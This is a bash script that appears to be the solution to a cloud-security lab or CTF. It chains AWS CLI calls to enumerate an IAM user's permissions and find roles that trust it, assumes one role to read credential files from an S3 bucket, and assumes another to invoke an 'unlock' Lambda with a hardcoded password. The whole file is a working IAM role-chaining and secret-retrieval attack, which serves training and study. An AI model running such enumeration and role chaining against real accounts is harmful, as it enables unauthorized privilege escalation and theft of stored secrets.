#!/usr/bin/env bash
# The whole attack path from the CLI, without switching roles in the console.
# Where: any shell with the AWS CLI and jq, logged in as the starting IAM user
# Author: Gresa Hisa
set -euo pipefail

ACCOUNT_ID=$(aws sts get-caller-identity --query Account --output text)
USER_ARN=$(aws sts get-caller-identity --query Arn --output text)
USER_NAME=${USER_ARN##*/}

# Which policies does my user have?
aws iam list-attached-user-policies --user-name "$USER_NAME"
aws iam list-user-policies --user-name "$USER_NAME"
aws iam list-groups-for-user --user-name "$USER_NAME"

# Which roles trust my user directly?
aws iam list-roles --output json | jq -r --arg arn "$USER_ARN" \
  '.Roles[] | select(.AssumeRolePolicyDocument | tostring | contains($arn)) | .RoleName'

# Run one command as a role without overwriting the user's credentials
as_role() {
  local role=$1; shift
  local key secret token
  read -r key secret token <<< "$(aws sts assume-role \
    --role-arn "arn:aws:iam::$ACCOUNT_ID:role/$role" --role-session-name lab \
    --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)"
  AWS_ACCESS_KEY_ID=$key AWS_SECRET_ACCESS_KEY=$secret AWS_SESSION_TOKEN=$token "$@"
}

# Role 1: read the vault
BUCKET=wareville-powerplant-vault-$ACCOUNT_ID
as_role PowerPlantAuditRole aws s3 ls "s3://$BUCKET" --recursive
as_role PowerPlantAuditRole aws s3 cp "s3://$BUCKET/ops-access.txt" -
as_role PowerPlantAuditRole aws s3 cp "s3://$BUCKET/password.txt" -

# Role 2: unlock the plant
as_role PowerPlantOpsRole aws lambda invoke --region us-east-1 \
  --function-name PowerPlantUnlock --cli-binary-format raw-in-base64-out \
  --payload '{"password":"TechoWasHere99"}' out.json
cat out.json
echo
